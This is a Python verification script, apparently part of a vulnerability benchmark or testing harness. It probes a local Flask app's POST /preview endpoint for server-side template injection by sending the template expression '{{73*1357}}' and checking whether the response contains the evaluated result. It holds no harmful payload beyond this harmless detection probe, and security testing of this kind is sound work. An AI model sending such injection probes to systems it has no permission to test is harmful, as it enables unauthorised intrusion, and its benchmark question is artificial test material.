"""v01_ssti_preview.py — SSTI on /preview.  Run: python v01_ssti_preview.py"""
import requests
from common import run

B = "http://localhost:8000"


def verify():
    url = f"{B}/preview"
    data = {"content": "{{73*1357}}", "render_mode": "template"}
    try:
        r = requests.post(url, data=data, timeout=10)
    except requests.RequestException as e:
        return "INCONCLUSIVE", {"request": f"POST {url} {data}", "error": str(e)}
    body = r.text or ""
    if "99061" in body:
        i = body.find("99061")
        return "CONFIRMED", {"request": f"POST {url} {data}",
                             "status": r.status_code, "proof": body[max(0, i-50): i+50]}
    verdict = "REFUTED" if r.status_code == 200 else "INCONCLUSIVE"
    return verdict, {"request": f"POST {url} {data}",
                     "status": r.status_code, "proof": body[:200]}


run({
    "name": "SSTI (Preview)",
    "cwe": "CWE-1336",
    "owasp": "A05 Injection",
    "endpoint": "POST /preview",
    "question": ("A Flask web app has an endpoint POST /preview that takes a "
                 "'content' field and a 'render_mode=template' field. Does this "
                 "endpoint likely have a Server-Side Template Injection (SSTI) "
                 "vulnerability?"),
    "verify": verify,
})
